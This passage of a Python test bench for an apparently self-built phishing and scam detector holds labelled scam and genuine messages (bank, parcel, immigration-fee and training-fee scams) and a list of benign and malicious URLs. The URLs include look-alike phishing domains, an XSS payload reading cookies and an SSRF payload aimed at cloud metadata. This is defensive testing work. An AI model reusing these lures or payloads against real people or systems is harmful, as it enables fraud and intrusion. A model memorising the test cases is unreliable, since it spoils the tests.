    {'name': 'DE set 2 (email): Sehr geehrter Kunde, ab dem 15.11. ist d', 'label': 'scam', 'mode': 'email', 'sender': 'VR Bank <service@vr-sicherheitscenter.org>', 'body': 'Sehr geehrter Kunde, ab dem 15.11. ist die Nutzung des Online-Bankings nur noch mit dem neuen Sicherheitsverfahren möglich. Bitte führen Sie den Datenabgleich jetzt durch: https://vr-banking-sicherheit.org', 'subject': 'Neues Sicherheitsverfahren'},
    {'name': 'DE set 2 (email): Ihre Zahlungsmethode ist abgelaufen. Ihr', 'label': 'scam', 'mode': 'email', 'sender': 'Amazon <account@amazon-kundenservice.de-konto.com>', 'body': 'Ihre Zahlungsmethode ist abgelaufen. Ihr Prime-Abo wird pausiert. Aktualisieren Sie Ihre Zahlungsinformationen innerhalb von 24 Stunden: https://amazon-prime-zahlung.de-konto.com', 'subject': 'Zahlungsmethode abgelaufen'},
    {'name': 'DE set 2 (email): Mahnung: Offene Forderung 189,90 €. Soll', 'label': 'scam', 'mode': 'email', 'sender': 'Inkasso Zentrale <mahnung@inkasso-zentrale-de.com>', 'body': 'Mahnung: Offene Forderung 189,90 €. Sollten Sie nicht innerhalb von 3 Tagen zahlen, leiten wir ein gerichtliches Mahnverfahren ein und beauftragen ein Inkassobüro. Zahlungsdetails im Anhang.', 'subject': 'Letzte Mahnung'},
    {'name': 'DE set 2 (sms): Hallo Papa, mein Handy ist ins Wasser ge', 'label': 'scam', 'mode': 'sms', 'sender': '+49 1573 1234567', 'body': 'Hallo Papa, mein Handy ist ins Wasser gefallen, das ist meine neue Nummer. Kannst du mir 1.450 € überweisen? Ich zahle es nächste Woche zurück. Sag Mama erstmal nichts.'},
    {'name': 'DE set 2 (sms): Hermes: Ihre Sendung wurde wegen unvolls', 'label': 'scam', 'mode': 'sms', 'sender': '+34 612 345 678', 'body': 'Hermes: Ihre Sendung wurde wegen unvollständiger Adresse zurückgehalten. Neue Zustellung beantragen und 1,50 € Gebühr zahlen: https://hermes-zustellung.info/de'},
    {'name': 'DE set 2 (sms): Ihr Termin bei Dr. Weber ist am Dienstag', 'label': 'safe', 'mode': 'sms', 'sender': 'Praxis', 'body': 'Ihr Termin bei Dr. Weber ist am Dienstag, 14.11., um 10:15 Uhr. Bitte bringen Sie Ihre Versichertenkarte mit.'},
    {'name': "DE set 2 (social): Hey, ich bin's! Ich hab ein neues Konto,", 'label': 'scam', 'mode': 'sms', 'sender': '', 'body': "Hey, ich bin's! Ich hab ein neues Konto, das alte wurde gehackt. Kannst du mir schnell 200 € per PayPal schicken? Ist echt dringend, erklär ich dir später."},
    {'name': 'DE set 2 (social): Hallo! Ich möchte Ihre Jacke kaufen und ', 'label': 'scam', 'mode': 'sms', 'sender': '', 'body': 'Hallo! Ich möchte Ihre Jacke kaufen und habe schon bezahlt. Bitte klicken Sie auf den Link, um die Zahlung zu bestätigen und das Geld zu erhalten: https://vinted-zahlung-de.com/receive'},
    {'name': 'DE set 2 (social): Super Fotos von gestern! Schick mir mal ', 'label': 'safe', 'mode': 'sms', 'sender': '', 'body': 'Super Fotos von gestern! Schick mir mal die von der Bootstour, wenn du Zeit hast 😊'},
    {'name': 'DE set 2 (telegram): Guten Tag! Unsere Firma sucht Mitarbeite', 'label': 'scam', 'mode': 'sms', 'sender': '', 'body': 'Guten Tag! Unsere Firma sucht Mitarbeiter für Online-Bewertungen. Verdienst bis zu 500 € pro Tag. Kontaktieren Sie uns auf Telegram: @hr_jobs_de'},
    {'name': 'DE set 2 (telegram): Exklusives Signal: Diese Kryptowährung s', 'label': 'scam', 'mode': 'sms', 'sender': '', 'body': 'Exklusives Signal: Diese Kryptowährung steigt garantiert um 300 %. Investieren Sie jetzt risikofrei über unsere Plattform: https://crypto-gewinn.io'},
    {'name': 'DE set 2 (telegram): Erinnerung: Das Elterntreffen ist morgen', 'label': 'safe', 'mode': 'sms', 'sender': '', 'body': 'Erinnerung: Das Elterntreffen ist morgen um 18 Uhr in der Aula. Bitte kurz Bescheid geben, ob ihr kommt.'},
    {'name': 'DE set 2 (call): Guten Tag, hier ist der Microsoft Suppor', 'label': 'scam', 'mode': 'call', 'sender': '+49 89 99887766', 'body': 'Guten Tag, hier ist der Microsoft Support. Ihr Computer ist mit einem Virus infiziert. Bitte installieren Sie AnyDesk, damit unser Techniker das Problem per Fernwartung beheben kann.'},
    {'name': 'DE set 2 (call): Hallo, hier ist die Praxis Dr. Weber, wi', 'label': 'safe', 'mode': 'call', 'sender': '+49 30 5556677', 'body': 'Hallo, hier ist die Praxis Dr. Weber, wir müssen Ihren Termin am Dienstag leider verschieben. Bitte rufen Sie uns unter der bekannten Nummer zurück.'},

    # — immigration / visa fee scams (fictional company names; built from a real 2026 email series and sales call) —
    {"name": "Immigration fee (dev): Maple Route, About the process", "label": "scam", "mode": "email", "sender": "Dana Fields <dana.fields@mail.mapleroute.example>", "body": "Good Day Jordan Lee,\nHope this email finds you well\nTo immigrate to Canada, here are the steps you need to follow:\n1. Pay your application fees: Pay the required fees to start the assessment on your visa application. Payments are accepted only by banks with debit or credit cards (Visa and MasterCard). Applicants receive transaction transcript, payment receipt and Contract Agreement between the applicant and Maple Route Immigration, that we are obliged to provide you with the services the applicant paid for.\nPersonalized Immigration Assessment - 950 CAD$\nAn initial evaluation of your case by a licensed RCIC, to understand your pathway and available options.\nMinimal first Installment - 300 CAD$ - begin documents and questionnaire stage.\nSecond Installment - 650 CAD$, Before sending the documents for Assessment.\n2. Create an Online Immigration System (OIS): By starting the assessment stage straight away, you will gain access to the Online Immigration System (OIS) - a unique platform that allows you to track the progress of your application.\n3. Determine your eligibility: Check if you meet the eligibility criteria for immigration to Canada.\n5. Submit your application: Complete and submit the required application forms. Pay the necessary fees and provide biometrics, if required.\n9. Receive confirmation from the Canadian Government: Once your application is approved, you will receive a Confirmation document. This allows you to move to Canada.\nPlease note that these steps are a general overview. It is recommended to consult official government federal corporations like ours for accurate and up-to-date information.\nBest regards,\nDana Fields Immigration Agent Phone: +1 (613) 555-0117 Our website: mapleroute.example", "subject": "Maple Route, About the process"},
    {"name": "Immigration fee (dev): Maple Route, About us - Steps", "label": "scam", "mode": "email", "sender": "Dana Fields <dana.fields@mail.mapleroute.example>", "body": "Hello Jordan Lee,\nI trust this email finds you well.\nThere are very simple steps by which you can easily find out all that information directly from the Canadian Government website.\nStep 1: Write down canada.ca in Google (Canadian government website)\nStep 3: Choose the Option \"Business and industry\".\nStep 4: Choose the option \"Find a corporation\".\nStep 5: Choose \"Canada's Bussiness Registries\".\nStep 6: In Field \"Find businesses within Canada\", search \"maple route consultancy\".\nStep 7: Confirm that our business is registered business in Canada!!!\nNow that you have checked our company and you have determined that we are who we say we are, I would like to introduce you to our Legal Team.\nMaple Route is proud to offer our clients the best legal team of Canadian registered lawyers and RCICs (Regulated Canadian Immigration Consultants), fully licensed and ready to help with all of your visa application needs.\nOur success rate in obtaining visas for our clients is unmatched, and we take pride in helping people from all over the world make Canada their new home.\nContact us today to schedule a consultation with our team of experts, and let us help you make your Canadian dream a reality.\nDana Fields Immigration Agent", "subject": "Maple Route, About us - Steps"},
    {"name": "Immigration fee (dev): A woman called about my Canada immigration appli", "label": "scam", "mode": "call", "sender": "", "body": "A woman called about my Canada immigration application before the email came. She had a thick accent. She directly asked how I was funded. I said family support and that I need to talk with my family and asked for a week. She said she can only give me till Monday, so I told her to call Monday noon. Then she emailed the fees: 950 CAD assessment, pay by card."},
    {"name": "Immigration fee (dev): Canada work visa available! No IELTS required, 1", "label": "scam", "mode": "sms", "sender": "+923001234567", "body": "Canada work visa available! No IELTS required, 100% visa guarantee. Processing fee only Rs 150,000 advance, rest after visa. Limited seats, apply before Friday. WhatsApp 0300-1234567"},
    {"name": "Immigration fee (dev): UK Skilled Worker visa with sponsorship! Certifi", "label": "scam", "mode": "sms", "sender": "+447700900123", "body": "UK Skilled Worker visa with sponsorship! Certificate of Sponsorship available for care workers. Pay the processing fee of £4,500 to start your file today. Spots are limited."},
    {"name": "Immigration fee (dev): Your PR assessment result", "label": "scam", "mode": "email", "sender": "Australia Migration Desk <info@ausmigrate.example>", "body": "Dear Applicant, Congratulations! Your free assessment for Australian permanent residency is positive. We are a government-approved migration agency. To begin your application, pay the file opening fee of 1,200 USD by credit card. Visa approval guaranteed within 3 months.", "subject": "Your PR assessment result"},
    {"name": "Immigration fee (dev): LMIA approved job offer available for sale in Al", "label": "scam", "mode": "sms", "sender": "+15875550199", "body": "LMIA approved job offer available for sale in Alberta. Price 25,000 CAD, work permit guaranteed. Serious buyers only."},
    {"name": "Immigration fee (dev): Caller said he is an immigration consultant from", "label": "scam", "mode": "call", "sender": "", "body": "Caller said he is an immigration consultant from Toronto. He asked how much money I have in savings and who is sponsoring me. He said the Express Entry program closes Friday so I must pay the assessment fee of 500 dollars today by debit card."},
    {"name": "Immigration fee (genuine): Acknowledgement of Receipt", "label": "safe", "mode": "email", "sender": "IRCC <IRCC.DoNotReply-NePasRepondre.IRCC@cic.gc.ca>", "body": "Dear Jordan Lee, We have received your application for permanent residence under the Express Entry program. Your application number is E001234567. Please do not reply to this email. To check the status of your application, sign in to your IRCC secure account.", "subject": "Acknowledgement of Receipt"},
    {"name": "Immigration fee (genuine): Request to pay fees", "label": "safe", "mode": "email", "sender": "IRCC <IRCC.DoNotReply-NePasRepondre.IRCC@cic.gc.ca>", "body": "Dear Jordan Lee, Your application for permanent residence is in process. Please pay the right of permanent residence fee of $575 online through your IRCC secure account within 30 days. Do not send cash or cheques.", "subject": "Request to pay fees"},
    {"name": "Immigration fee (genuine): Retainer agreement", "label": "safe", "mode": "email", "sender": "Priya Shah RCIC <priya@shahimmigration.example>", "body": "Hi Jordan, as discussed on our consultation, please find our retainer agreement attached. Our professional fee is $3,000 CAD, payable in two installments by credit card or bank transfer. I am a Regulated Canadian Immigration Consultant, CICC licence number R512345, and you can verify me on the CICC public register.", "subject": "Retainer agreement"},
    {"name": "Immigration fee (genuine): Offer of admission", "label": "safe", "mode": "email", "sender": "Admissions <admissions@university.example>", "body": "Congratulations on your admission to the MSc Computer Science program. To secure your seat, pay the tuition deposit of CAD 2,000. After we receive it we will issue your Letter of Acceptance, which you need for your study permit application.", "subject": "Offer of admission"},
    {"name": "Immigration fee (genuine): Hey! My visa interview went well today, they sai", "label": "safe", "mode": "sms", "sender": "+12025550144", "body": "Hey! My visa interview went well today, they said the passport will be returned in a week. Let's celebrate this weekend"},
    {"name": "Immigration fee (genuine): Appointment confirmation", "label": "safe", "mode": "email", "sender": "VFS Global <donotreply@vfshelpline.example>", "body": "Your biometrics appointment at the Visa Application Centre is confirmed for 20 Nov at 10:00. Bring your passport and the appointment letter. The biometric fee was already paid online.", "subject": "Appointment confirmation"},
    {"name": "Immigration fee (genuine): Express Entry draw results", "label": "safe", "mode": "email", "sender": "CIC News <news@cicnews.example>", "body": "IRCC held an Express Entry draw yesterday inviting 3,000 candidates for permanent residence. The minimum CRS score was 491. Candidates who received an invitation have 60 days to submit their application and pay the processing fees.", "subject": "Express Entry draw results"},
    {"name": "Immigration fee (genuine): Your offer and relocation", "label": "safe", "mode": "email", "sender": "HR <hr@company.example>", "body": "Hi Jordan, we're happy to offer you the Software Engineer role in Berlin. We will sponsor your EU Blue Card visa and cover the visa fee and relocation costs. Our immigration lawyers will contact you next week.", "subject": "Your offer and relocation"},
    {"name": "Immigration fee (langs): کینیڈا ورک ویزا دستیاب ہے، بغیر آئیلٹس، سو فیصد", "label": "scam", "mode": "sms", "sender": "+923001112233", "body": "کینیڈا ورک ویزا دستیاب ہے، بغیر آئیلٹس، سو فیصد گارنٹی۔ پروسیسنگ فیس ڈیڑھ لاکھ ایڈوانس جمع کروائیں، باقی ویزا کے بعد۔"},
    {"name": "Immigration fee (langs): Italy work visa available bina IELTS, 100% guara", "label": "scam", "mode": "sms", "sender": "+923001112233", "body": "Italy work visa available bina IELTS, 100% guarantee. Processing fee 2 lakh advance jama karwain, baqi visa lagne ke baad. Jaldi rabta karein"},
    {"name": "Immigration fee (langs): कनाडा वर्क परमिट उपलब्ध, बिना आईईएलटीएस, 100% गा", "label": "scam", "mode": "sms", "sender": "+919812345678", "body": "कनाडा वर्क परमिट उपलब्ध, बिना आईईएलटीएस, 100% गारंटी। प्रोसेसिंग फीस 50,000 एडवांस जमा करें।"},
    {"name": "Immigration fee (langs): Visado de trabajo para Canadá garantizado al 100", "label": "scam", "mode": "sms", "sender": "+34612345678", "body": "Visado de trabajo para Canadá garantizado al 100%. Pague un anticipo de 500 euros por transferencia para abrir su expediente."},
    {"name": "Immigration fee (langs): Arbeitserlaubnis für Kanada garantiert, ohne Spr", "label": "scam", "mode": "sms", "sender": "+4915112345678", "body": "Arbeitserlaubnis für Kanada garantiert, ohne Sprachnachweis! Zahlen Sie eine Anzahlung von 400 € per Überweisung, um Ihren Antrag zu starten."},
    {"name": "Immigration fee (langs_genuine): Yaar mera visa interview kal hai, main pakka tim", "label": "safe", "mode": "sms", "sender": "+923331234567", "body": "Yaar mera visa interview kal hai, main pakka time pe aaunga. Dua karna"},
    {"name": "Immigration fee (held): Next steps for your Canadian work permit", "label": "scam", "mode": "email", "sender": "Global Visa Partners <apply@globalvisa.example>", "body": "Dear Sir, following our phone conversation, we confirm you are eligible for the Canadian Federal Skilled Worker program. As an authorized agent of IRCC we can process your work permit quickly. The evaluation fee is 750 USD, payable today by Visa or MasterCard. Seats for this intake are limited and the offer expires on Friday.", "subject": "Next steps for your Canadian work permit"},
    {"name": "Immigration fee (held): Hello, NZ work visa 2026 open now. Guaranteed jo", "label": "scam", "mode": "sms", "sender": "+447911123456", "body": "Hello, NZ work visa 2026 open now. Guaranteed job + visa, no interview. Send a registration fee of $300 to start. Reply YES"},
    {"name": "Immigration fee (held): The man said he works for a Canadian immigration", "label": "scam", "mode": "call", "sender": "", "body": "The man said he works for a Canadian immigration company and that I had been preselected. He asked how much savings my family has and said I need to pay a 400 dollar file opening fee by card before Wednesday or my spot will be given to someone else."},
    {"name": "Immigration fee (held): Saudia Arabia driver job, visa + ticket free. Si", "label": "scam", "mode": "sms", "sender": "+923211234567", "body": "Saudia Arabia driver job, visa + ticket free. Sirf medical aur processing fees 80,000 advance jama karwain. Seats limited"},
    {"name": "Immigration fee (held): Your profile has been approved", "label": "scam", "mode": "email", "sender": "Express Visa Canada <team@expressvisa.example>", "body": "Congratulations! Your profile has been approved for immigration to Canada. We are a government-approved agency. To begin, pay the application processing fee of 899 CAD in two installments. You will then get access to our online immigration portal.", "subject": "Your profile has been approved"},
    {"name": "Immigration fee (held): Biometrics instruction letter", "label": "safe", "mode": "email", "sender": "IRCC <IRCC.DoNotReply-NePasRepondre.IRCC@cic.gc.ca>", "body": "Dear applicant, you must give your biometrics within 30 days. Take this letter to a visa application centre. If you have not paid the biometrics fee, pay it online at canada.ca before your appointment.", "subject": "Biometrics instruction letter"},
    {"name": "Immigration fee (held): Consultation follow-up", "label": "safe", "mode": "email", "sender": "Maya Chen <maya@chenlaw.example>", "body": "Hi Jordan, thanks for the call. As a licensed immigration lawyer (Law Society of Ontario), I can help with your spousal sponsorship. My fee is $2,500 for the full application. There's no rush; review the engagement letter and let me know.", "subject": "Consultation follow-up"},
    {"name": "Immigration fee (held): Reminder: your immigration consultation with Ana", "label": "safe", "mode": "sms", "sender": "+16135550100", "body": "Reminder: your immigration consultation with Ana at Northbridge Settlement Services is tomorrow at 2pm. This free service is funded by IRCC for newcomers."},
    {"name": "Immigration fee (held): Meet universities in Toronto", "label": "safe", "mode": "email", "sender": "Study Abroad Fair <events@studyfair.example>", "body": "Join our free study abroad fair to meet Canadian universities and learn about study permits, scholarships and part-time work rules. Registration is free.", "subject": "Meet universities in Toronto"},
    {"name": "Immigration fee (fresh): Pre-approval notice", "label": "scam", "mode": "email", "sender": "Canadian Immigration Services Desk <desk@cis-desk.example>", "body": "Dear Candidate, we are pleased to inform you that you have been pre-approved for Canadian permanent residency. Our licensed consultants will prepare your file. Pay the initial evaluation fee of 650 CAD by credit card within 48 hours to secure your place. We work in partnership with the Government of Canada.", "subject": "Pre-approval notice"},
    {"name": "Immigration fee (fresh): Poland work permit 2026! Factory job, salary 150", "label": "scam", "mode": "sms", "sender": "+923009998877", "body": "Poland work permit 2026! Factory job, salary 1500 euro. No IELTS, no interview. File charges 3 lakh, 1 lakh advance. Contact on WhatsApp"},
    {"name": "Immigration fee (fresh): They called saying I won a spot in the Canada im", "label": "scam", "mode": "call", "sender": "", "body": "They called saying I won a spot in the Canada immigration lottery and the visa is guaranteed. The agent asked how much I could pay and wanted the processing fee by Western Union today."},
    {"name": "Immigration fee (fresh): Your eligibility", "label": "scam", "mode": "email", "sender": "Australia Skilled Migration <info@ausskill.example>", "body": "Thank you for registering. Based on your profile you qualify for subclass 189. Please verify our company on the ASIC business register to confirm we are a registered business. Then pay the assessment fee of 499 AUD to begin.", "subject": "Your eligibility"},
    {"name": "Immigration fee (fresh): Invitation to apply", "label": "safe", "mode": "email", "sender": "IRCC <IRCC.DoNotReply-NePasRepondre.IRCC@cic.gc.ca>", "body": "You have received an invitation to apply for permanent residence through Express Entry. You have 60 days to submit a complete application in your account. Fees are paid online through the portal.", "subject": "Invitation to apply"},
    {"name": "Immigration fee (fresh): Study permit letter", "label": "safe", "mode": "email", "sender": "Registrar <registrar@college.example>", "body": "Your enrolment is confirmed. Attached is your enrolment verification letter for your study permit extension. Tuition for the winter term is due on January 10.", "subject": "Study permit letter"},
    {"name": "Immigration fee (fresh): Hi Jordan, it's Sam from the settlement agency.", "label": "safe", "mode": "sms", "sender": "+15195550188", "body": "Hi Jordan, it's Sam from the settlement agency. Your free workshop on Canadian work permits is on Thursday at 6pm. See you there!"},
    {"name": "Immigration fee (fresh): Your policy", "label": "safe", "mode": "email", "sender": "Travel Insurance <noreply@travelins.example>", "body": "Thank you for buying travel medical insurance for your visitor visa. Your Visa card was charged 120 USD. Your policy document is attached.", "subject": "Your policy"},
    # — phone number from a different state than the company —
    {"name": "Phone location (dev): Recruiter from Dallas firm, local number", "label": "safe", "mode": "email", "sender": "Jen <jen@lonestartalent.example>", "body": "Hi Jordan, Lone Star Talent (Dallas, TX 75201) has a SOC Analyst opening with a named client, Texas Instruments. Call me at (214) 555-0144 if interested.", "subject": "SOC Analyst role"},
    {"name": "Phone location (held): Package from Austin", "label": "safe", "mode": "sms", "sender": "+12015550100", "body": "Your order from Austin, TX shipped today. Track it in the app.", "subject": ""},
    {"name": "Phone location (fresh): Toll-free support line", "label": "safe", "mode": "email", "sender": "Support <help@shop.example>", "body": "Our team is based in Seattle, WA 98101. Questions? Call 1-800-555-0100.", "subject": "Order received"},
    # — pay-to-train "training and placement" job scams (fictional company names; built from a real 2026 email and call) —
    {"name": "Training fee (dev): Urgent opening at Northpeak", "label": "scam", "mode": "email", "sender": "Ravi Kumar <ravi@northpeakstaffing.example>", "body": "Hello Jordan,\nGreetings from NORTHPEAK STAFFING. We are serving Fortune 500+ organizations all over the USA and have a lot of openings in IT, Finance, Healthcare and Engineering.\nAs an employee you are entitled to: annual compensation from $65,000 to $80,000, 14 days of yearly paid leave, Medical, Dental and Vision benefits, life insurance plan and 401k.\nTRAINING PROCESS: Our blended online training gives you hands-on experience on live projects. We do not put you in any bond or contract because we charge you an upfront fee of $600 for your training which acts as a security deposit, as it will be returned to you with your salary when you join our client's project.\nMARKETING & PLACEMENT: A dedicated expert will work on your resume. Strong marketing team with reach to all the prime vendors, resulting in assured placement in 4-6 weeks after we get the OPT/CPT approval.\nWe are an E-Verified company, hence authorized to get your OPT Extension.\nSend me your updated resume ASAP.\nRavi Kumar, US IT Recruiter", "subject": "URGENT OPENING in NORTHPEAK STAFFING"},
    {"name": "Training fee (dev): Recruiter call, data scientist", "label": "scam", "mode": "call", "sender": "+1 551-555-0132", "body": "Recruiter called, quoted my resume. Said they have an urgent Data Scientist opening at a client but he can't tell me the client name. 100% placement. No contract or bond needs to be signed. 6 weeks training, flexible, 2 hours a week, $600 for training. After training they will market my profile to vendors and payroll will be through their company.", "subject": ""},
    {"name": "Training fee (held): Training & placement text", "label": "scam", "mode": "sms", "sender": "+14695550177", "body": "Hi Jordan, this is Neha from Brightlane IT. We have guaranteed placement for Java developer roles. 4 week training, training fee only $450, refundable with your first salary. OPT/CPT candidates welcome. Interested?", "subject": ""},
    {"name": "Training fee (held): Bench marketing", "label": "scam", "mode": "email", "sender": "Kiran <kiran@techvista.example>", "body": "Hi, our marketing team will market your profile to tier one vendors after our 6 week Salesforce training. The training fee is $800, payable before we start. Placement is guaranteed for hard-working candidates.", "subject": "Salesforce training and placement"},
    {"name": "Training fee (fresh): Call notes: QA tester", "label": "scam", "mode": "call", "sender": "", "body": "A man from a staffing company called. He said they have an undisclosed client hiring QA testers and I will be placed after 5 weeks of training. I just need to pay 700 dollars for the training first. He said there is no contract.", "subject": ""},
    {"name": "Training fee (dev): Interview invite", "label": "safe", "mode": "email", "sender": "Alex Moore <alex.moore@company.example>", "body": "Hi Jordan, thanks for applying to the Data Analyst position at Riverbend Health. We'd like to schedule a 30-minute phone screen with our hiring manager this week. Please share a few times that work for you.", "subject": "Data Analyst interview"},
    {"name": "Training fee (held): Paid apprenticeship", "label": "safe", "mode": "email", "sender": "Talent Team <careers@bigbank.example>", "body": "Congratulations! You've been accepted into our 12-week paid software engineering apprenticeship. Training is free, and you'll earn $28/hour from day one. Your offer letter and contract are attached for signature.", "subject": "Your apprenticeship offer"},
    {"name": "Training fee (fresh): Recruiter with named client", "label": "safe", "mode": "sms", "sender": "+15715550190", "body": "Hi Jordan, Priya from Insight Global. I have a contract-to-hire SOC Analyst role with Capital One in McLean, $38/hr on W2. Are you open to a quick call today?", "subject": ""},
    {"name": "Training fee (fresh): Bootcamp ad", "label": "safe", "mode": "email", "sender": "Code Academy <news@codeacademy.example>", "body": "Our 12-week data analytics bootcamp starts in January. Tuition is $3,900, with scholarships available. Graduates get career coaching, but job placement is not guaranteed.", "subject": "Bootcamp starts January"},
    {"name": "Training fee (held): Employer covers training", "label": "safe", "mode": "email", "sender": "HR <hr@logistics.example>", "body": "Welcome aboard! Your two weeks of onboarding training are paid, and the company covers all training costs. Please bring your ID and bank details for payroll on your first day.", "subject": "First day details"},
]


BROWSER_CASES = [  # (name, url, request type, label) — benign: risk < 30 · notice: 30–54 · malicious: ≥ 30
    ("Google search about wire transfers", "https://www.google.com/search?q=how+to+wire+transfer+money+safely&rlz=1C1GCEA", "main_frame", "benign"),
    ("YouTube video", "https://www.youtube.com/watch?v=dQw4w9WgXcQ", "main_frame", "benign"),
    ("Gmail inbox", "https://mail.google.com/mail/u/0/#inbox", "main_frame", "benign"),
    ("GitHub releases page", "https://github.com/anthropics/anthropic-sdk-python/releases", "main_frame", "benign"),
    ("Amazon product page", "https://www.amazon.com/dp/B0CHX1W1XY?ref=ppx_yo2ov_dt_b_product_details&th=1", "main_frame", "benign"),
    ("Chase dashboard", "https://secure.chase.com/web/auth/dashboard#/dashboard/overview", "main_frame", "benign"),
    ("PayPal sign-in", "https://www.paypal.com/signin?returnUri=%2Fmyaccount%2Fsummary", "main_frame", "benign"),
    ("Microsoft sign-in", "https://login.microsoftonline.com/common/oauth2/v2.0/authorize?client_id=4765445b&response_type=code&scope=openid%20profile&redirect_uri=https%3A%2F%2Fwww.office.com%2Flanding", "main_frame", "benign"),
    ("Google sign-in", "https://accounts.google.com/v3/signin/identifier?continue=https%3A%2F%2Fmail.google.com%2Fmail%2F&flowName=GlifWebSignIn", "main_frame", "benign"),
    ("News: hospital ransomware attack", "https://www.bleepingcomputer.com/news/security/hospital-chain-hit-by-ransomware-attack/", "main_frame", "benign"),
    ("Blog: how pig-butchering scams work", "https://krebsonsecurity.com/2026/09/how-pig-butchering-scams-work/", "main_frame", "benign"),
    ("CFPB: what is a routing number", "https://www.consumerfinance.gov/ask-cfpb/what-is-a-routing-number-en-1867/", "main_frame", "benign"),
    ("Wikipedia: SQL injection", "https://en.wikipedia.org/wiki/SQL_injection", "main_frame", "benign"),
    ("Stack Overflow: UNION SELECT question", "https://stackoverflow.com/questions/1234567/how-does-union-select-work-in-mysql", "main_frame", "benign"),
    ("IRS refunds page", "https://www.irs.gov/refunds", "main_frame", "benign"),
    ("Google Analytics beacon", "https://www.google-analytics.com/g/collect?v=2&tid=G-ABC123&en=page_view&dl=https%3A%2F%2Fexample.com%2F", "ping", "benign"),
    ("Web font", "https://fonts.gstatic.com/s/ibmplexsans/v19/zYXgKVElMYYaJe8bpLHnCwDKhd.woff2", "font", "benign"),
    ("CDN script", "https://cdn.jsdelivr.net/npm/chart.js@4.4.0/dist/chart.umd.min.js", "script", "benign"),
    ("Zoom meeting link", "https://us02web.zoom.us/j/1234567890?pwd=QWERTY", "main_frame", "benign"),
    ("Reddit r/Scams thread", "https://www.reddit.com/r/Scams/comments/1abc23/got_a_text_about_an_unpaid_toll/", "main_frame", "benign"),
    ("News: deepfake voice scams", "https://www.nytimes.com/2026/10/01/technology/deepfake-voice-scam-calls.html", "main_frame", "benign"),
    ("Walmart product page", "https://www.walmart.com/ip/Apple-AirPods-Pro-2nd-Generation/1752657021", "main_frame", "benign"),
    ("LinkedIn job post", "https://www.linkedin.com/jobs/view/3891234567/", "main_frame", "benign"),
    ("Bank of America sign-in", "https://secure.bankofamerica.com/login/sign-in/signOnV2Screen.go", "main_frame", "benign"),
    ("USPS tracking", "https://tools.usps.com/go/TrackConfirmAction?tLabels=9400111899223197428490", "main_frame", "benign"),
    ("Apple ID", "https://appleid.apple.com/account/manage", "main_frame", "benign"),
    ("Python installer download", "https://www.python.org/ftp/python/3.13.0/python-3.13.0-amd64.exe", "main_frame", "notice"),
    ("Look-alike PayPal phishing page", "http://paypa1-secure-login.top/account-suspended/verify-account", "main_frame", "malicious"),
    ("BBB scam payment page", "https://harriscollect.payweb360.com/login?consent=true&logintoken=DD7CC95F", "main_frame", "malicious"),
    ("Scam domain hidden in a redirect", "https://shop.example.com/out?to=https%3A%2F%2Fpayweb360.com%2Fpay", "main_frame", "malicious"),
    ("USPS name on a .top site", "https://usps-redelivery-hold.top/track?id=US9514901185421", "main_frame", "malicious"),
    ("Brand domain used as a subdomain", "https://apple.com.icloud-verify-id.info/login", "main_frame", "malicious"),
    ("Microsoft name on an unofficial site", "https://microsoft-account-security-alert.com/verify", "main_frame", "malicious"),
    ("Punycode look-alike", "http://xn--pypal-4ve.com/signin", "main_frame", "malicious"),
    ("Login page on a raw IP address", "http://203.0.113.9/secure/login.php", "main_frame", "malicious"),
    ("Fake Flash update download", "https://download-update-flashplayer.xyz/setup.exe", "main_frame", "malicious"),
    ("Crypto wallet-drainer airdrop", "https://free-crypto-airdrop.click/connect-wallet?promo=nft-airdrop-claim", "main_frame", "malicious"),
    ("Link carrying an XSS payload", "https://search.example.com/?q=%3Cscript%3Ealert(document.cookie)%3C%2Fscript%3E", "main_frame", "malicious"),
    ("Link carrying an SSRF payload", "https://www.example-shop.com/fetch?url=http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2F", "main_frame", "malicious"),
]


# ══════════════════════════════════════════════════════════════════════════════
# RUNNER
# ══════════════════════════════════════════════════════════════════════════════
class Bench:
    def __init__(self, target: str, live_ai: bool):
        self.tmp = tempfile.mkdtemp(prefix="pg_sandbox_")
        self.data_path = os.path.join(self.tmp, "training.json")
        self.live_ai = live_ai
        self.guard = EgressGuard(live_ai)
        self.guard.install()
        real = {k: os.environ.get(k, "") for k in ("ANTHROPIC_API_KEY", "GEMINI_API_KEY", "GOOGLE_API_KEY")}
        os.environ["PHISHGUARD_DATA"] = self.data_path              # combined build
        os.environ["PHISHGUARD_DATA_DIR"] = os.path.join(self.tmp, "pg")   # standalone PhishGuard
        os.environ["SOC_DATA_DIR"] = os.path.join(self.tmp, "soc")         # SOC dashboard
        for k in ("SOC_ADMIN_TOKEN", "PHISHGUARD_TOKEN", "PHISHGUARD_URL", "SOC_BROWSER_TOKEN", "PORT"):
            os.environ.pop(k, None)
        if not live_ai:
            os.environ["ANTHROPIC_API_KEY"] = SIM_KEY
            os.environ["GEMINI_API_KEY"] = SIM_KEY
        self.real_keys = real
        name = "sandbox_target_" + re.sub(r"\W", "_", os.path.basename(target))
        spec = importlib.util.spec_from_file_location(name, target)
        self.mod = importlib.util.module_from_spec(spec)
        sys.modules[name] = self.mod
        spec.loader.exec_module(self.mod)
        self.target = os.path.basename(target)
        self.has_pg = hasattr(self.mod, "phishguard_scan")
        self.has_soc = hasattr(self.mod, "analyze_request")
        self.has_browser = hasattr(self.mod, "analyze_browser_url")
        self.has_ioc = self.has_soc and "known_scam_ioc" in getattr(self.mod, "THREAT_INTEL", {})
        if self.has_pg and hasattr(self.mod, "PG_DATA_PATH"):
            self.data_path = self.mod.PG_DATA_PATH
        self.net = FakeInternet(live_ai)
        self.net.install(self.mod)
        self.client = self.mod.app.test_client()
        self.results: list[dict] = []
        self.metrics: dict = {}
        self.ai_keys = {"claude": getattr(self.mod, "ANTHROPIC_API_KEY", ""), "gemini": getattr(self.mod, "GEMINI_API_KEY", "")}

    # ── helpers ──
    def record(self, suite, name, passed, expected, actual, detail=None):
        self.results.append({"target": self.target, "suite": suite, "name": name, "passed": None if passed is None else bool(passed), "expected": expected,
                             "actual": actual, "detail": detail or {}})

    def set_ai(self, claude: bool, gemini: bool):
        if self.has_pg:
            self.mod.ANTHROPIC_API_KEY = self.ai_keys["claude"] if claude else ""
            self.mod.GEMINI_API_KEY = self.ai_keys["gemini"] if gemini else ""

    def reset(self):
        m = self.mod
        if self.has_soc:
            with m._lock:
                m.logs.clear(); m.alerts.clear(); m.rate_windows.clear(); m.BLOCKLIST.clear(); m._alert_seen.clear()
                for k in m._counters:
                    m._counters[k] = 0
        if self.has_browser:
            with m._bdb_lock:
